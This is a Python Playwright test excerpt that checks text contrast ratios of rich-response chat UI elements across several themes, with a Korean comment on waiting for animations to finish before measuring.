def _ratio(page, scratch, selector):
    node = page.locator(selector).first
    node.evaluate("(el) => el.scrollIntoView({ block: 'center' })")
    ink = node.evaluate(INK)
    node.evaluate("(el) => { el.style.color = 'transparent'; }")
    floor = scratch.evaluate(AVERAGE, base64.b64encode(node.screenshot()).decode("ascii"))
    node.evaluate("(el) => { el.style.color = ''; }")
    return _contrast(ink, floor)


# _chat은 풍부한 응답 표식이 붙으면 돌아오지만, 메시지 등장 애니메이션은 그 뒤에도
# 잠깐 계속된다. 캡처의 안정 대기가 그 움직임을 기다리게 두는 대신, 카드가 그려지고
# 폰트가 실리고 해당 메시지 안의 애니메이션이 멈춘 뒤에 재는 것이 실제 화면 준비
# 신호에 맞는다. 범위는 해당 메시지로만 한정한다(화면 다른 곳의 무한 애니메이션은
# 측정과 무관하다).
READY = """() => {
  const article = document.querySelector('.assistant-message[data-rich-response="true"]');
  if (!article || !article.querySelector('.assistant-content .rich-response .a2ui-surface')) return false;
  if (document.fonts.status !== 'loaded') return false;
  return article.getAnimations({ subtree: true }).every((item) => item.playState !== 'running');
}"""


@requires_browser
@pytest.mark.parametrize("theme", ["padiem-glass", "light", "dark", "cinematic", "padiem-home"])
def test_labels_values_and_button_text_are_readable_in_every_theme(browser, base, theme):
    page = _chat(browser, base, _fence(sample()), flag=True, theme=theme)
    page.wait_for_function(READY)
    scratch = page.context.new_page()
    ratios = {
        "caption": _ratio(page, scratch, ".a2ui-text--caption"),
        "value": _ratio(page, scratch, ".a2ui-row > .a2ui-text:not(.a2ui-text--caption)"),
        "button": _ratio(page, scratch, ".a2ui-button"),
    }
    assert all(value >= 4.5 for value in ratios.values()), ratios
